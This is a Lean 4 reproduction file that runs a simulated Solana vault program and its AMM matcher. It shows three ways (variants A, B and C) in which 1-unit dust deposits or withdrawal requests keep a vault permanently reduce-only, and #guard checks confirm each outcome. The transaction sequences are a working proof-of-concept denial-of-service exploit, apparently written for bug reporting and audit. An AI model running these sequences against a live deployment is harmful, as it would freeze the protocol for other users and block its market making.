import Percolator.Vault.Abi.Vault
import Percolator.Vault.CrossAudit
import Percolator.OracleAmmMatcher

/-!
# Repro.VaultDustPinOp9

Executable witness on REAL compiled `Percolator.PercolatorVault.dispatch` linked directly to
REAL `Percolator.Core.dispatch`, REAL `Percolator.OracleAmmMatcher.dispatch`, and classic SPL Token
(`defaultCpiHandler`), proving that a dust attacker (`$0.000001` = 1 raw unit) defeats Issue `#194`
Op 9 (`SettleMaturedWithdrawVault`) and keeps `totalPendingShares > 0` — blocking Op 8
(`CancelVaultAmmExit`) with `VErr.withdrawAlreadyPending (515)` and leaving the vault AMM
permanently reduce-only (`AErr.paused = 600`) — via THREE independent bypasses (A, B, and C at the end of the file: Op 6 cancel + Op 5 re-request in one transaction restarts `withdrawUnlockSlot` on a `withdrawDelaySlots > 0` vault):

1. **Variant A (Single receipt, any vault with `lockupSlots > 0`):**
   `handleDepositVault` (Op 2) accepts top-ups onto a receipt that already has
   `pendingWithdrawShares > 0`, and `pvApplyDepositReceipt` unconditionally overwrites
   `receipt.lastDepositSlot := curSlot`. Because `handleSettleMaturedWithdrawVault` (Op 9) enforces
   `curSlot >= lastDepositSlot + lockupSlots` (`VErr.lockupActive = 501`), depositing 1 raw unit
   (`1` share) once per `lockupSlots` prevents any keeper from ever settling the matured dust
   request.
   - Control (without top-up): Op 9 succeeds (`rc = 0`), `totalPendingShares` hits `0`, Op 8
     succeeds (`rc = 0`), and `OracleAmmMatcher` Op 2 reopens for risk-increasing quotes (`rc = 0`).
   - Attack (after 1-unit Op 2 top-up): Op 9 fails `501 (lockupActive)`, Op 8 fails
     `515 (withdrawAlreadyPending)`, and `OracleAmmMatcher` Op 2 fails `600 (paused)`.

2. **Variant B (Two alternating receipts, any vault with `withdrawDelaySlots > 0`, even `lockupSlots == 0`):**
   `handleRequestWithdrawVault` (Op 5) allows queueing `reqShares = 1` on a second receipt `R_2`
   one slot before `R_1` matures (`totalPendingShares: 1 -> 2`). When a keeper settles `R_1` via
   Op 9 at `R_1`'s unlock slot, `R_1` auto-closes and refunds 100% of `R_1`'s rent to the attacker,
   dropping `totalPendingShares` from `2 -> 1` (still `> 0`). Op 9 on `R_2` fails
   `514 (withdrawTimerActive)`, Op 8 fails `515 (withdrawAlreadyPending)`, and `OracleAmmMatcher`
   Op 2 fails `600 (paused)`.
-/
namespace Repro.VaultDustPinOp9

open LeanSVM LeanSVM.Verify Percolator Percolator.PercolatorVault
open Percolator.Vault.Audit Percolator.Vault.Abi Percolator.Vault.CrossAudit
open Percolator.OracleAmmMatcher

abbrev pvRec2Key : Pubkey := ⟨34, 0, 0, 0⟩

private def writeSlice (arr : Array UInt8) (off : Nat) (bs : List UInt8) : Array UInt8 :=
  match bs with
  | [] => arr
  | b :: rest => writeSlice (if off < arr.size then arr.set! off b else arr) (off + 1) rest

private def mkBytesAt (sz : Nat) (fs : List (Nat × List UInt8)) : ByteArray :=
  ⟨fs.foldl (fun acc (off, bs) => writeSlice acc off bs) (Array.replicate sz 0)⟩

private def readMemBytes (mem : UInt64 → UInt8) (ptr : UInt64) (len : Nat) : ByteArray :=
  ⟨Array.ofFn (n := len) fun i => mem (ptr + UInt64.ofNat i.val)⟩

/-- Materialize `Chain.accts` across tracked keys so multi-tx chains do not nest lazy `commitTx`
    closures. Preserves exact `accts` values for every key in `vaultKeys`. -/
def vaultKeys : List Pubkey :=
  [pvVaultKey, pvRecKey, pvRec2Key, pvOwnerKey, pvDestTokKey, pvDexKey,
   pvPflKey, pvAuthKey, pvMintKey, pvDexVaultKey, pvAmmCtxKey, pvFeedKey]

def forceChain (c : Chain) (keys : List Pubkey) : Chain :=
  { WitnessAuto.mkChain c.slot (keys.filterMap fun k => c.accts k) with
    unixTimestamp := c.unixTimestamp }

/-- Fast flat-memory CPI dispatcher linking REAL `Percolator.Core.dispatch` (`pvPercKey`),
    REAL `Percolator.OracleAmmMatcher.dispatch` (`pvMatcherKey`), and classic SPL Token
    (`defaultCpiHandler`). Materializes callee account buffers into `ByteArray`s to avoid
    nested `UInt64 → UInt8` closure blowup during `#eval`/`#guard`. -/
def flatVaultCoreAmmCpi (slot ts : UInt64) : VerifyCpiHandler := fun mem inv =>
  let calleeId := memReadPubkey mem inv.progKeyPtr
  let runReal (callee : Ptr → SolanaM Unit) : UInt64 × (UInt64 → UInt8) :=
    let metas := List.range inv.metasLen.toNat |>.map fun i =>
      let mp := inv.metasPtr + UInt64.ofNat (i * 16)
      let kp := memReadU64 mem mp
      let w  := mem (mp + 8) != 0
      let sg := mem (mp + 9) != 0
      (memReadPubkey mem kp, w, sg)
    let txMetas : List TxAccMeta := metas.map fun (k, w, _) => ⟨k, w⟩
    let signers : List Pubkey := metas.filterMap fun (k, _, sg) => if sg then some k else none
    let accts : List ChainAcct := inv.infos.map fun info =>
      ⟨memReadPubkey mem info.keyPtr, memReadPubkey mem info.ownerPtr,
       memReadU64 mem info.lamportsPtr, readMemBytes mem info.dataPtr info.dataLen.toNat, false⟩
    let ixData := readMemBytes mem inv.dataPtr inv.dataLen.toNat
    let c0 : Chain := { WitnessAuto.mkChain slot accts with unixTimestamp := ts }
    match callee ACC_MEM_LO (serializeTx c0 txMetas signers ixData calleeId) with
    | .err e _ => (e, mem)
    | .ok () sPost =>
      let cPost := commitTx c0 txMetas signers sPost
      let diffs : List (CpiAccountInfo × UInt64 × ByteArray) :=
        inv.infos.filterMap fun info =>
          let k := memReadPubkey mem info.keyPtr
          match cPost.accts k with
          | some a => some (info, a.lamports, a.data)
          | none => none
      let mem' : UInt64 → UInt8 := fun addr =>
        match diffs.find? fun (info, _, data) =>
          (addr >= info.lamportsPtr && addr < info.lamportsPtr + 8) ||
          (addr >= info.dataPtr && addr < info.dataPtr + UInt64.ofNat data.size) with
        | some (info, lam, data) =>
          if addr >= info.lamportsPtr && addr < info.lamportsPtr + 8 then
            ((lam >>> UInt64.ofNat ((addr - info.lamportsPtr).toNat * 8)) &&& 0xFF).toUInt8
          else
            data.get! (addr - info.dataPtr).toNat
        | none => mem addr
      (0, mem')
  if calleeId == pvPercKey then runReal Percolator.Core.dispatch
  else if calleeId == pvMatcherKey then runReal Percolator.OracleAmmMatcher.dispatch
  else defaultCpiHandler mem inv

/-- Execute REAL `PercolatorVault.dispatch` linked to REAL Core + OracleAmmMatcher + SPL Token. -/
def runVaultLinked (c : Chain) (ms : List TxAccMeta) (sg : List Pubkey)
    (ix : ByteArray) : UInt64 × Chain :=
  let s0 :=
    { serializeTxWithCpi c ms sg ix pvPid (flatVaultCoreAmmCpi c.slot c.unixTimestamp) with
      linkedCalleeProgs := [pubkeyToBytes pvPercKey, pubkeyToBytes pvMatcherKey] }
  match Percolator.PercolatorVault.dispatch ACC_MEM_LO s0 with
  | .ok () sPost => (0, forceChain (commitTx c ms sg sPost) vaultKeys)
  | .err e _ => (e, c)

/-- Execute REAL `OracleAmmMatcher.dispatch` directly. -/
def runAmmDirect (c : Chain) (ms : List TxAccMeta) (sg : List Pubkey)
    (ix : ByteArray) : UInt64 × Chain :=
  match Percolator.OracleAmmMatcher.dispatch ACC_MEM_LO (serializeTx c ms sg ix pvMatcherKey) with
  | .ok () sPost => (0, forceChain (commitTx c ms sg sPost) vaultKeys)
  | .err e _ => (e, c)

def mkVaultCfg (totSh lockup delay totPend : UInt64) : ChainAcct :=
  ⟨pvVaultKey, pvPid, 1_000_000,
    mkBytesAt PvOff.size.toNat
      [(PvOff.magic.toNat, u32ToLeBytes MAGIC_PVAULT),
       (PvOff.pdaBump.toNat, [255]),
       (PvOff.allowedCount.toNat, [1]),
       (PvOff.percProg.toNat, pubkeyToBytes pvPercKey),
       (PvOff.dex.toNat, pubkeyToBytes pvDexKey),
       (PvOff.vaultPortfolio.toNat, pubkeyToBytes pvPflKey),
       (PvOff.totalShares.toNat, u64ToLeBytes totSh),
       (PvOff.allowedMatcherProg.toNat, pubkeyToBytes pvMatcherKey),
       (PvOff.allowedMarkets.toNat, u64ToLeBytes 1),
       (PvOff.lockupSlots.toNat, u64ToLeBytes lockup),
       (PvOff.withdrawDelaySlots.toNat, u64ToLeBytes delay),
       (PvOff.totalPendingShares.toNat, u64ToLeBytes totPend)],
    false⟩

def mkRecWithLastDep (key owner : Pubkey)
    (shares lastDep pending unlock reqSlot exitCap : UInt64)
    (lamports : UInt64 := 1_000_000) : ChainAcct :=
  ⟨key, pvPid, lamports,
    mkBytesAt PvRecOff.size.toNat
      [(PvRecOff.magic.toNat, u32ToLeBytes MAGIC_PVREC),
       (PvRecOff.vault.toNat, pubkeyToBytes pvVaultKey),
       (PvRecOff.owner.toNat, pubkeyToBytes owner),
       (PvRecOff.shares.toNat, u64ToLeBytes shares),
       (PvRecOff.lastDepositSlot.toNat, u64ToLeBytes lastDep),
       (PvRecOff.pendingWithdrawShares.toNat, u64ToLeBytes pending),
       (PvRecOff.withdrawUnlockSlot.toNat, u64ToLeBytes unlock),
       (PvRecOff.startSlot.toNat, u64ToLeBytes lastDep),
       (PvRecOff.withdrawRequestSlot.toNat, u64ToLeBytes reqSlot),
       (PvRecOff.exitCapPayout.toNat, u64ToLeBytes exitCap),
       (PvRecOff.minShares.toNat, u64ToLeBytes shares),
       (PvRecOff.lastAccrualSlot.toNat, u64ToLeBytes lastDep)],
    false⟩

def mkVaultPflBound (cap : UInt64) : ChainAcct :=
  ⟨pvPflKey, pvPercKey, 1_000_000,
    mkBytesAt PflOff.size.toNat
      [(PortfolioHeader.magicOff.toNat, u32ToLeBytes MAGIC_PORTFOLIO),
       (PortfolioHeader.dexOff.toNat, pubkeyToBytes pvDexKey),
       (PortfolioHeader.ownerOff.toNat, pubkeyToBytes pvAuthKey),
       (PortfolioHeader.capitalOff.toNat, u64ToLeBytes cap),
       (PortfolioHeader.matcherCtxOff.toNat, pubkeyToBytes pvAmmCtxKey)],
    false⟩

/-- Full 1856-byte `OracleAmmCtx` with an armed exit (`exitRequestSlot = 5`, `exitUnlockSlot = 15`). -/
def mkArmedAmmCtx (exitReq exitUnlock : UInt64) : ChainAcct :=
  let sOff := AmmOff.slotsBase.toNat
  ⟨pvAmmCtxKey, pvMatcherKey, 1_000_000,
    mkBytesAt AmmOff.size.toNat
      [(AmmOff.magic.toNat, u32ToLeBytes MAGIC_MRET),
       (AmmOff.lpPfl.toNat, pubkeyToBytes pvPflKey),
       (AmmOff.dex.toNat, pubkeyToBytes pvDexKey),
       (AmmOff.baseSpreadBps.toNat, u64ToLeBytes 10),
       (AmmOff.reduceSpreadBps.toNat, u64ToLeBytes 5),
       (AmmOff.allowedCount.toNat, [1]),
       (AmmOff.allowedMarkets.toNat, u64ToLeBytes 1),
       (AmmOff.confMultBps.toNat, u64ToLeBytes 10_000),
       (AmmOff.maxUtilBps.toNat, u64ToLeBytes 10_000),
       (AmmOff.percolatorProg.toNat, pubkeyToBytes pvPercKey),
       (AmmOff.cooldownSlots.toNat, u64ToLeBytes 10),
       (AmmOff.exitRequestSlot.toNat, u64ToLeBytes exitReq),
       (AmmOff.exitUnlockSlot.toNat, u64ToLeBytes exitUnlock),
       (sOff + AmmSlotOff.feedType.toNat, [OracleAdapter.FEED_PYTH_V2]),
       (sOff + AmmSlotOff.flags.toNat, [1]),
       (sOff + AmmSlotOff.imBps.toNat, [0xe8, 0x03]), -- 1000 bps
       (sOff + AmmSlotOff.maxInvQty.toNat, u64ToLeBytes 1_000_000),
       (sOff + AmmSlotOff.maxFillQty.toNat, u64ToLeBytes 100_000),
       (sOff + AmmSlotOff.maxFeedAge.toNat, u64ToLeBytes 100),
       (sOff + AmmSlotOff.maxConfBps.toNat, u64ToLeBytes 500),
       (sOff + AmmSlotOff.feedAccount.toNat, pubkeyToBytes pvFeedKey),
       (sOff + AmmSlotOff.feedOwner.toNat, pubkeyToBytes pvFeedProgKey),
       (sOff + AmmSlotOff.feedId.toNat, pubkeyToBytes pvFeedIdKey),
       (sOff + AmmSlotOff.lastFeedPrice.toNat, u64ToLeBytes 1_000_000),
       (sOff + AmmSlotOff.minMm.toNat, u64ToLeBytes 1_000)],
    false⟩

/-- 80-byte `OracleAmmQuote` (Op 2) risk-increasing quote (`mode = 0`, `k = 1`, `mid = 1`, `qty = 10_000`). -/
def ammOpenQuoteIx : ByteArray :=
  mkBytesAt 80
    [(0, [2, 1]),                  -- op = 2, k = 1
     (24, u64ToLeBytes 1),         -- reqSeq = 1
     (32, [0, 1, 0]),              -- mode = 0 (risk-increasing), takerIsLong = 1, isRamping = 0
     (40, u64ToLeBytes 1),         -- mid = 1
     (48, u64ToLeBytes 10_000),    -- maxQty = 10_000
     (64, u64ToLeBytes 1_000_000), -- markP = 1_000_000
     (72, u64ToLeBytes 500)]       -- maxMove = 500

def ammQuoteMetas : List TxAccMeta :=
  [⟨pvAmmCtxKey, true⟩, ⟨pvFeedKey, false⟩, ⟨pvPflKey, false⟩]

def settleMetasFor (recKey : Pubkey) : List TxAccMeta :=
  withdrawVaultMetas pvVaultKey recKey pvOwnerKey pvDestTokKey pvDexKey pvPflKey
    pvAuthKey pvMintKey pvDexVaultKey splTokenProgId pvPercKey

def reqMetasFor (recKey : Pubkey) : List TxAccMeta :=
  requestWithdrawMetas pvVaultKey recKey pvOwnerKey pvPflKey pvPercKey

/-! ### Variant A: Single Receipt + `lockupSlots > 0` (`Op 2` Top-Up Resets `lastDepositSlot`) -/

def variantAChain0 : Chain :=
  mkChainTs 110 1000
    [mkVaultCfg 1_000_000 100 10 1,
     mkRecWithLastDep pvRecKey pvOwnerKey 1 10 1 20 10 1,
     mkOwnerLamAcct pvOwnerKey 5_000_000,
     mkSplTokAcct pvDestTokKey pvOwnerKey 1_000,
     mkDexAcct 1_000_000 1_000_000,
     mkVaultPflBound 1_000_000,
     mkMintAcct,
     mkSplTokAcct pvDexVaultKey pvDexVaultKey 1_000_000,
     mkArmedAmmCtx 5 15,
     mkOpenFeedAcct]

def variantAControlRes : UInt64 × UInt64 × UInt64 × UInt64 :=
  let (rcSettle, c1) := runVaultLinked variantAChain0 (settleMetasFor pvRecKey) [] settleMaturedIx
  let (rcCancel, c2) := runVaultLinked c1 ammExitTestMetas [] cancelAmmExitIx
  let (rcQuote, _) := runAmmDirect c2 ammQuoteMetas [] ammOpenQuoteIx
  let v1 := readVault (c1.acctOrEmpty pvVaultKey).data
  (rcSettle, v1.totalPendingShares, rcCancel, rcQuote)

#eval
  let (rcSettle, pend, rcCancel, rcQuote) := variantAControlRes
  s!"Control: rcSettle={rcSettle}, totalPending={pend}, rcCancel={rcCancel}, rcQuote={rcQuote}"

#guard variantAControlRes == (0, 0, 0, 0)

def variantAAttackRes : UInt64 × UInt64 × UInt64 × UInt64 × UInt64 × UInt64 × UInt64 × UInt64 :=
  let (rcDep, c1) := runVaultLinked variantAChain0 depTestMetas [pvOwnerKey] (depositVaultIx 1)
  let r1 := readReceipt (c1.acctOrEmpty pvRecKey).data
  let v1 := readVault (c1.acctOrEmpty pvVaultKey).data
  let (rcSettle110, _) := runVaultLinked c1 (settleMetasFor pvRecKey) [] settleMaturedIx
  let c209 := { c1 with slot := 209 }
  let (rcSettle209, _) := runVaultLinked c209 (settleMetasFor pvRecKey) [] settleMaturedIx
  let (rcCancel, _) := runVaultLinked c209 ammExitTestMetas [] cancelAmmExitIx
  let (rcQuote, _) := runAmmDirect c209 ammQuoteMetas [] ammOpenQuoteIx
  (rcDep, r1.lastDepositSlot, r1.pendingWithdrawShares, v1.totalPendingShares,
   rcSettle110, rcSettle209, rcCancel, rcQuote)

#eval
  let (rcDep, lastDep, pend, totPend, rcS110, rcS209, rcCan, rcQ) := variantAAttackRes
  s!"VariantA: rcDep={rcDep}, lastDep={lastDep}, pend={pend}, totPend={totPend}, rcSettle110={rcS110}, rcSettle209={rcS209}, rcCancel={rcCan}, rcQuote={rcQ}"

#guard variantAAttackRes ==
  (0, 110, 1, 1, VErr.lockupActive, VErr.lockupActive, VErr.withdrawAlreadyPending, AErr.paused)

/-! ### Variant B: Two Alternating Receipts + `lockupSlots == 0`, `withdrawDelaySlots > 0` -/

def variantBChain0 : Chain :=
  mkChainTs 149 1000
    [mkVaultCfg 1_000_000 0 100 1,
     mkRecWithLastDep pvRecKey  pvOwnerKey 1 10 1 150 50 1 1_000_000,
     mkRecWithLastDep pvRec2Key pvOwnerKey 1 10 0 0   0  0 1_000_000,
     mkOwnerLamAcct pvOwnerKey 5_000_000,
     mkSplTokAcct pvDestTokKey pvOwnerKey 0,
     mkDexAcct 1_000_000 1_000_000,
     mkVaultPflBound 1_000_000,
     mkMintAcct,
     mkSplTokAcct pvDexVaultKey pvDexVaultKey 1_000_000,
     mkArmedAmmCtx 5 15,
     mkOpenFeedAcct]

def variantBAttackRes : UInt64 × UInt64 × Bool × UInt64 × UInt64 × UInt64 × UInt64 × UInt64 :=
  let (rcReq2, c1) := runVaultLinked variantBChain0 (reqMetasFor pvRec2Key) [pvOwnerKey] (requestWithdrawIx 1)
  let c150 := { c1 with slot := 150 }
  let (rcSettle1, c2) := runVaultLinked c150 (settleMetasFor pvRecKey) [] settleMaturedIx
  let v2 := readVault (c2.acctOrEmpty pvVaultKey).data
  let own2 := (c2.acctOrEmpty pvOwnerKey).lamports
  let (rcSettle2, _) := runVaultLinked c2 (settleMetasFor pvRec2Key) [] settleMaturedIx
  let (rcCancel, _) := runVaultLinked c2 ammExitTestMetas [] cancelAmmExitIx
  let (rcQuote, _) := runAmmDirect c2 ammQuoteMetas [] ammOpenQuoteIx
  (rcReq2, rcSettle1, (c2.accts pvRecKey).isNone, own2, v2.totalPendingShares,
   rcSettle2, rcCancel, rcQuote)

#eval
  let (rcReq2, rcS1, reaped, own2, totPend, rcS2, rcCan, rcQ) := variantBAttackRes
  s!"VariantB: rcReq2={rcReq2}, rcSettle1={rcS1}, r1Reaped={reaped}, bobLam={own2}, totPend={totPend}, rcSettle2={rcS2}, rcCancel={rcCan}, rcQuote={rcQ}"

#guard variantBAttackRes ==
  (0, 0, true, 6_000_000, 1, VErr.withdrawTimerActive, VErr.withdrawAlreadyPending, AErr.paused)

/-! ### Variant C: One receipt, `withdrawDelaySlots > 0`: Op 6 + Op 5 in one transaction restarts the timer -/

def variantCChain0 : Chain :=
  mkChainTs 149 1000
    [mkVaultCfg 1_000_000 0 100 1,
     mkRecWithLastDep pvRecKey pvOwnerKey 1 10 1 150 50 1 1_000_000,
     mkOwnerLamAcct pvOwnerKey 5_000_000,
     mkSplTokAcct pvDestTokKey pvOwnerKey 0,
     mkDexAcct 1_000_000 1_000_000,
     mkVaultPflBound 1_000_000,
     mkMintAcct,
     mkSplTokAcct pvDexVaultKey pvDexVaultKey 1_000_000,
     mkArmedAmmCtx 5 15,
     mkOpenFeedAcct]

/-- Slot 149: the request matures at 150. The owner cancels (Op 6) and re-requests (Op 5) in one
    transaction; the unlock slot moves to 149 + 100 = 249. At slot 150 no keeper can settle. -/
def variantCAttackRes : UInt64 × UInt64 × UInt64 × UInt64 × UInt64 × UInt64 :=
  let (rcCan6, c1) := runVaultLinked variantCChain0 (cancelWithdrawMetas pvVaultKey pvRecKey pvOwnerKey) [pvOwnerKey] cancelWithdrawIx
  let (rcReq5, c2) := runVaultLinked c1 (reqMetasFor pvRecKey) [pvOwnerKey] (requestWithdrawIx 1)
  let r2 := readReceipt (c2.acctOrEmpty pvRecKey).data
  let v2 := readVault (c2.acctOrEmpty pvVaultKey).data
  let c150 := { c2 with slot := 150 }
  let (rcSettle150, _) := runVaultLinked c150 (settleMetasFor pvRecKey) [] settleMaturedIx
  let (rcCancel, _) := runVaultLinked c150 ammExitTestMetas [] cancelAmmExitIx
  let (rcQuote, _) := runAmmDirect c150 ammQuoteMetas [] ammOpenQuoteIx
  (rcCan6 + rcReq5, r2.withdrawUnlockSlot, v2.totalPendingShares, rcSettle150, rcCancel, rcQuote)

#eval
  let (rcOps, unlock, totPend, rcS, rcCan, rcQ) := variantCAttackRes
  s!"VariantC: rcCancel6+Request5={rcOps}, unlockSlot={unlock}, totPend={totPend}, rcSettle150={rcS}, rcCancel8={rcCan}, rcQuote={rcQ}"

#guard variantCAttackRes ==
  (0, 249, 1, VErr.withdrawTimerActive, VErr.withdrawAlreadyPending, AErr.paused)

end Repro.VaultDustPinOp9
